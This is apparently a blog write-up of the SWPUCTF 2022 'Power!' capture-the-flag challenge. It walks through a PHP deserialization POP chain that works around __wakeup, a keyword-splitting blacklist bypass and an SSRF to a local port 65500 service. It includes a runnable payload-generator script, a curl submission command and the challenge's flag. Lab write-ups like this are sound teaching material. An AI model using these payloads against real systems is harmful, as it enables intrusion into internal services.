---
title: "[SWPUCTF 2022 新生赛] Power!：PHP 反序列化「先内后外」绕过 __wakeup + Backdoor 改 local 打 65500 端口 SSRF 读 flag（2 图）"
date: 2026-10-13 16:27:00 +0800
categories: [CTF竞赛]
tags: [SWPUCTF, PHP反序列化, POP链, SSRF, __wakeup, curl, NSSCTF]
---

{% raw %}
NSSCTF 上 [SWPUCTF 2022 新生赛] Power! 的完整题解，按源码分析、信息收集、障碍拆解、EXP 构造、踩坑记录和知识点分九节。题目是 Image Viewer，flag 只在 127.0.0.1:65500 的本地服务里，入口用 file_get_contents 读取且黑名单拦 path 中的 "flag"，__wakeup 又把 FileViewer 的 local 锁回 80 端口。关键点是不用硬绕 __wakeup：利用反序列化「先内后外」时序，让内层 Backdoor 的 __destruct 在 __wakeup 之后重新把 local 改成 http://127.0.0.1:65500/，再借 __call → loadfile 里走 cURL 的对象方法发起 SSRF，把黑色名单关键词拆进 local 尾部绕过 path 检查。附可直接运行的 serialize() 生成脚本、base64 提交方式和最终 flag NSSCTF{d06c6698-899d-4979-897d-b17bf884de52}。

![image-20260908194704-7cbzp37](https://toxic1-sudo.github.io/assets/posts/swpuctf2022-power-unserialize-ssrf/image-20260908194704-7cbzp37.png)
![image-20260908194722-ojt7moy](https://toxic1-sudo.github.io/assets/posts/swpuctf2022-power-unserialize-ssrf/image-20260908194722-ojt7moy.png)

```

这是一个图像查看器
提交
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Image Viewer ~ @V@</title>
</head>
<body>
    <h1>This is a Image viewer</h1>
    <form action="/" method="get">
        <input type="text" placeholder="vergil.jpg" name="image_path">
        <button type="submit">submit</button>
    </form>
<?php
    class FileViewer{
        public $black_list = "flag";
        public $local = "http://127.0.0.1/";
        public $path;
        public function __call($f,$a){
            $this->loadfile();
        }
        public function loadfile(){
            if(!is_array($this->path)){
                if(preg_match("/".$this->black_list."/i",$this->path)){
                    $file = $this->curl($this->local."cheems.jpg");
                }else{
                    $file = $this->curl($this->local.$this->path);
                }
            }else{
                $file = $this->curl($this->local."cheems.jpg");
            }
            echo '<img src="data:jpg;base64,'.base64_encode($file).'"/>';
        }
        public function curl($path){
            $url = $path;
            $curl = curl_init();
            curl_setopt($curl, CURLOPT_URL, $url);
            curl_setopt($curl, CURLOPT_RETURNTRANSFER, 1);
            curl_setopt($curl, CURLOPT_HEADER, 0);
            $response = curl_exec($curl);
            curl_close($curl);
            return $response;
        }
        public function __wakeup(){
            $this->local = "http://127.0.0.1/";
        }
    }
    class Backdoor{
        public $a;
        public $b;
        public $superhacker = "hacker.jpg";
        public function goodman($i,$j){
            $i->$j = $this->superhacker;
        }
        public function __destruct(){
            $this->goodman($this->a,$this->b);
            $this->a->c();
        }
    }
    if(isset($_GET['source'])){
        highlight_file(__FILE__);
    }else{
        if(isset($_GET['image_path'])){
            $path = $_GET['image_path'];    //flag in /flag.php
            if(is_string($path)&&!preg_match("/http:|gopher:|glob:|php:/i",$path)){
                echo '<img src="data:jpg;base64,'.base64_encode(file_get_contents($path)).'"/>';
            }else{
                echo '<h2>Seriously??</h2><img src="data:jpg;base64,'.base64_encode(file_get_contents("cheems.jpg")).'"/>';
            }

        }else if(isset($_GET['path_info'])){
            $path_info = $_GET['path_info'];
            $FV = unserialize(base64_decode($path_info));
            $FV->loadfile();
        }else{
            $path = "vergil.jpg";
            echo '<h2>POWER!!</h2>
            <img src="data:jpg;base64,'.base64_encode(file_get_contents($path)).'"/>';
        }
    }
?>
</body>
<!-- ?source= -->
</html>
```

靶机：`http://node5.anna.nssctf.cn:24141/`
环境：PHP 7.4.30 + Apache
Flag：`NSSCTF{d06c6698-899d-4979-897d-b17bf884de52}`
类型：PHP 反序列化 POP 链 + SSRF（内网端口访问）

## 0. 一句话总结

利用 `Backdoor::__destruct` 触发 POP 链，先给内层 `FileViewer->local` 重新赋值成 65500 端口（绕过 `__wakeup` 对 local 的锁定，且不用死磕属性数 trick），再用拆字技巧（`local=/f` + `path=lag.php`）绕过对 "flag" 的黑名单，让 FileViewer 的 curl 通过 SSRF 去访问 `http://127.0.0.1:65500/flag.php` 拿到真 flag。

## 1. 题目源码与三个入口

访问首页（可通过 `?source=` 看源码）是一道 Image Viewer，HTML 表单有 `image_path` 参数，并定义了 `FileViewer`、`Backdoor` 两个类。PHP 逻辑分三个入口：

```
<?php
class FileViewer{
    public $black_list = "flag";             // 黑名单关键词，反序列化时可控
    public $local = "http://127.0.0.1/";     // SSRF 的目标前缀
    public $path;                             // 要读的路径

    // 调用一个【不存在】的方法时触发
    public function __call($f,$a){ $this->loadfile(); }

    public function loadfile(){
        if(!is_array($this->path)){
            // 注意：black_list 直接拼进正则 /xxx/i
            if(preg_match("/".$this->black_list."/i",$this->path)){
                $file = $this->curl($this->local."cheems.jpg");  // path 含黑名单词 → 读默认图
            }else{
                $file = $this->curl($this->local.$this->path);   // 否则 → SSRF 读 local+path ★
            }
        }else{
            $file = $this->curl($this->local."cheems.jpg");
        }
        echo '<img src="data:jpg;base64,'.base64_encode($file).'"/>';
    }

    public function curl($path){
        // 用 cURL 去访问任意 URL = SSRF 漏洞点
        $curl = curl_init();
        curl_setopt($curl, CURLOPT_URL, $path);
        curl_setopt($curl, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($curl, CURLOPT_HEADER, 0);
        $response = curl_exec($curl);
        curl_close($curl);
        return $response;
    }

    // 反序列化对象创建后自动触发 → 强制把 local 设回 80 端口
    public function __wakeup(){ $this->local = "http://127.0.0.1/"; }
}

class Backdoor{
    public $a;
    public $b;
    public $superhacker = "hacker.jpg";

    // 给 $i 对象的属性 $j 赋值为 superhacker
    public function goodman($i,$j){ $i->$j = $this->superhacker; }

    // 对象被销毁时触发 ★ 整条 POP 链的入口
    public function __destruct(){
        $this->goodman($this->a,$this->b);  // ① $this->a->{$this->b} = superhacker
        $this->a->c();                       // ② 调用 $this->a->c()
    }
}

if(isset($_GET['source'])){
    highlight_file(__FILE__);                // 入口①：读源码
}else{
    if(isset($_GET['image_path'])){          // 入口②：直接 file_get_contents
        $path = $_GET['image_path'];
        if(is_string($path) && !preg_match("/http:|gopher:|glob:|php:/i",$path)){
            echo base64_encode(file_get_contents($path));
        }else{ 读cheems.jpg }
    }else if(isset($_GET['path_info'])){     // 入口③：反序列化 ★
        $path_info = $_GET['path_info'];
        $FV = unserialize(base64_decode($path_info));  // base64解码后反序列化
        $FV->loadfile();                              // 反序列化后主动调 loadfile
    }else{ 默认vergil.jpg }
}
?>
<!-- ?source= -->
```

### 三个入口各自能干什么

| 入口 | 行为 | 限制 |
| --- | --- | --- |
| `?source=` | 显示源码 | 无 |
| `?image_path=` | `file_get_contents($path)` 读任意文件/URL | 只能传字符串，且禁用 `http:` `gopher:` `glob:` `php:` 协议头 → 打不了 SSRF |
| `?path_info=` | `unserialize(base64_decode($path_info))` → `$FV->loadfile()` | 反序列化入口，主战场 |

为什么入口②打不通：虽然能 `file_get_contents`，但正则禁掉了 `http:` 等协议，无法访问内网 65500 端口服务 → 只能走入口③反序列化，用 FileViewer 的 curl 做 SSRF。

## 2. 信息收集：flag 到底在哪

先用入口②读 `flag.php` 拿到关键提示：

```
good job, but there is no flag. I put my flag in intranet (127.0.0.1:65500).
outsider have no permissions to get it. if you want it, then you have to take it,
but you already knew the rules. try it
```

结论：真 flag 不在文件系统里，而在 127.0.0.1:65500 端口的内网 HTTP 服务上。外网直接 `curl node5:65500` 访问不到（超时/空）→ 必须借助服务器本地 FileViewer 的 curl，通过 SSRF 打 65500 端口。

## 3. 目标：让 curl 打到 65500 端口

FileViewer 读文件用的是：

```
curl($this->local . $this->path)
```

要访问 65500，最终 URL 必须是 `http://127.0.0.1:65500/`。而有两个障碍：

### 障碍①：`__wakeup` 把 `local` 锁死在 80 端口

`__wakeup` 每次反序列化对象后都会执行 `$this->local = "http://127.0.0.1/"`（80 端口）。如果直接改 `local` 为 65500，wakeup 会把它改回去。
（一开始踩的坑） 想用 属性数 trick（CVE-2016-7124）跳过 __wakeup，但靶机是 PHP 7.4.30，该漏洞影响 PHP < 7.0.10 / 5.6.25，以及 7.4.16 之前的"删末尾 `}`"变体 → 7.4.30 已修复，实测 `O:10:"FileViewer":4:{3个属性}` 直接 `unserialize` 返回 `false`，报 `loadfile() on bool`。这条路死了。

### 障碍②：黑名单只放行不含 "flag" 的 path

`loadfile` 里 `preg_match("/".$this->black_list."/i", $this->path)`，path 里含 "flag"（默认 black_list）就走 cheems.jpg 分支读不到。虽然 `black_list` 是 public 可控属性，可以改成别的词，但最终访问的路径里必须出现 flag.php 才能拿到内网 flag。
拆字绕过：`loadfile` curl 的是 `local + path`，黑名单只查 path。把 "flag" 拆开：

- `local = http://127.0.0.1:65500/f`（含 "f"）
- `path  = lag.php`（不含 "flag" → 黑名单检查通过）
- 拼接 → `http://127.0.0.1:65500/flag.php` ✅

## 4. 关键认知：`__wakeup` 根本不用绕（先内后外时序）

这是整题最核心、也最反直觉的一点。
PHP 反序列化从最内层开始：嵌套对象里，内层对象先被构造（触发它的魔术方法），外层对象后构造。利用这个顺序：

- 让 Backdoor 处在内层、FileViewer 结构上能先触发 Backdoor 的 `__destruct`。
- `Backdoor::__destruct` 里调用 `goodman($this->a, "local")`，给内层 FileViewer->local 重新赋值为 http://127.0.0.1:65500/f。
- 这个赋值发生在 __wakeup 固定 local 之后/之外，所以 wakeup 锁不住它。

通俗类比：`__wakeup` 像"入场安检"，强制把你包里的 local 设成 80；而 `__destruct` 像"出场后再偷偷把 local 换成 65500"。你不需要躲过安检（绕 wakeup），只要保证换 local 的动作发生在安检之后就行。

## 5. POP 链构造（完整 EXP）
### 5.1 触发链分析

`Backdoor::__destruct` 执行两件事：

```
$this->goodman($this->a, $this->b);  // $this->a->{$this->b} = superhacker
$this->a->c();                        // 调用 $this->a->c()
```

如果我们让 `$this->a` = 一个 `FileViewer` 对象：

- ① `goodman($file, "local")` → `$file->local = superhacker`（把 local 改成 65500）
- ② `$file->c()` → FileViewer 没有 c 方法 → 触发 `__call` → `__call` 里调用 `loadfile()` → 此时 `$file->local` 已经是 65500，`$file->path = "lag.php"` → curl `http://127.0.0.1:65500/f` + `lag.php` = 打 65500 的 flag.php

### 5.2 EXP 对象结构

```
// 内层 FileViewer（要被 Backdoor 改 local 的目标）
$file = new FileViewer();
$file->path = "lag.php";   // path 不含 "flag" → 黑名单检查通过

// Backdoor（触发 __destruct 的源，处在"能被 destruct 覆盖 local"的结构）
$back = new Backdoor();
$back->a = $file;                    // destruct 时 goodman($file,"local") 改 $file->local
$back->b = "local";                  // 要赋值的属性名 = local
$back->superhacker = "http://127.0.0.1:65500/f";  // 赋给 $file->local 的值（含 /f 用于拆字）

// 外层 FileViewer 当"容器"，把 Backdoor 塞进它的一个属性
// （入口会调 $FV->loadfile()，所以最外层必须是 FileViewer 才不会抛异常）
$a = new FileViewer();
$a->local = $back;   // 把 Backdoor 对象塞进 $a->local（动态属性当容器用）
```

### 5.3 反序列化执行时序

| 顺序 | 动作 | 结果 |
| --- | --- | --- |
| 1 | 反序列化外层 `$a`(FileViewer) | `$a->local` 先存的是 Backdoor 对象引用 |
| 2 | 构造内层 `$back`(Backdoor) 及其 `a`(内层 FileViewer) | 内层 FileViewer 触发 `__wakeup` → 其 local 被设 80 |
| 3 | Backdoor 触发 __destruct | ① `goodman($file,"local")` → `$file->local = "http://127.0.0.1:65500/f"`（覆盖掉 wakeup 的 80）② `$file->c()` → `__call` → `loadfile()` |
| 4 | `loadfile` | path=`lag.php` 不含 "flag" → else 分支 → `curl("http://127.0.0.1:65500/f" . "lag.php")` → curl http://127.0.0.1:65500/flag.php |
| 5 | 拿到 65500 返回内容 | base64 编码输出 → 解码即真 flag |

外层 `$a`(FileViewer) 自己也会被入口 `$FV->loadfile()` 调用一次，但它的 `local=80`、`path` 未设（`null`），curl 不到内容/空，不影响内部 destruct 链拿 flag。

### 5.4 生成脚本（本机可跑）

```
<?php
// pow.php —— 在装有 PHP 的本机运行: php pow.php
class FileViewer{
    public $black_list = "flag";
    public $local = "http://127.0.0.1/";
    public $path;
}
class Backdoor{
    public $a;
    public $b;
    public $superhacker = "hacker.jpg";
}

$file = new FileViewer();
$file->path = "lag.php";                       // path 不含 flag → 黑名单过

$back = new Backdoor();
$back->a = $file;                              // destruct 会改 $file->local
$back->b = "local";
$back->superhacker = "http://127.0.0.1:65500/f";  // 含 /f，和 lag.php 拼出 flag.php

$a = new FileViewer();                          // 外层容器（保证入口能调 loadfile）
$a->local = $back;                              // Backdoor 塞进 local 属性

$ser = serialize($a);
echo "serialize:\n$ser\n\n";
echo "b64:\n".base64_encode($ser)."\n";
```

### 5.5 提交方式

```
# 用 base64 序列化串作为 path_info 参数，GET 提交（curl 会自动 URL 编码）
curl -G --data-urlencode "path_info=<上面生成的base64>" \
     "http://node5.anna.nssctf.cn:24141/"

# 响应里有 <img src="data:jpg;base64,XXXX"/>，把 XXXX base64 解码即 flag
```

## 6. 完整的攻击链图

```
提交 base64 → path_info 参数
    │
    ▼
unserialize(外层 FileViewer)
    │  外层 FileViewer->local = Backdoor 对象（容器）
    ▼
反序列化到内层 Backdoor
    │
    ▼  Backdoor::__destruct（对象回收时）
    ├─① goodman(内层 FileViewer, "local")
    │      → 内层 FileViewer->local = "http://127.0.0.1:65500/f"   （覆盖 wakeup 的 80）
    └─② 内层 FileViewer->c()  → 方法不存在 → __call
              │
              ▼  __call → loadfile()
              ├─ path = "lag.php"，不含 "flag" → 过黑名单
              └─ curl("http://127.0.0.1:65500/f" + "lag.php")
                        │
                        ▼  SSRF 打内网
                 http://127.0.0.1:65500/flag.php
                        │
                        ▼
                 返回 flag → base64 输出 → 解码
```

## 7. 踩坑记录（排雷）

| 我一开始的错误思路 | 为什么错 | 正确做法 |
| --- | --- | --- |
| 以为 `preg_match("/".$black_list." /i")` 带空格、`flag.php` 能绕过 | 那是看错的源码，真实靶机是 `/flag/i` 无空格，`flag.php` 含 "flag" 会被拦 | 别信手贴源码，用 `?source=` / `image_path` 读真实源码；用拆字（`/f`+`lag.php`）绕黑名单 |
| 死磕属性数 trick 跳 __wakeup | PHP 7.4.30 已修复 CVE-2016-7124，`unserialize` 返回 false | 用"先内后外 + `__destruct` 里 goodman 覆盖 local"绕 wakeup，不需要跳它 |
| 以为 `local` 必须在序列化里直接写 65500 | `__wakeup` 会无条件把 local 设回 80 | 让 Backdoor 的 __destruct 在 wakeup 之后给 local 重新赋值 |
| 手动拼序列化串 | `s:N` 长度、属性数极易算错 → unserialize false | 用 `serialize()` 真实对象自动生成，杜绝手拼 |

## 8. 核心新知识点（重点记忆）

- 反序列化"先内后外"是 POP 链时序核心：内层对象先构造、先触发魔术方法。设计 POP 链时，让"先执行"的动作（改 local）发生在内层 destruct，让"拦你的"wakeup 只作用在外层或更早的内层对象上。
- __wakeup 锁定的属性，可以在 __destruct 里再被覆盖——不必死磕绕过 wakeup 本身（属性数 trick 在新版 PHP 已修）。
- 黑名单拆字绕过：服务器检查的是 `local+path` 拼接结果里的关键词，但只用正则查 `path`。把敏感词拆进 `local` 尾部，让 `path` 不含该词即可绕过。
- curl 做 SSRF：`file_get_contents` 禁协议头时，换一个内部走 cURL 的对象方法即可拿到 SSRF 能力。
- 读源码不要信手贴的：优先从服务器真实拉源码（`?source=`、文件读取漏洞），否则一个空格的差异就能带偏整个思路。

## 9. 最终 Flag

```
NSSCTF{d06c6698-899d-4979-897d-b17bf884de52}
```

记录时间：2026-09-08 | 平台：NSSCTF（node5.anna.nssctf.cn:24141）
{% endraw %}
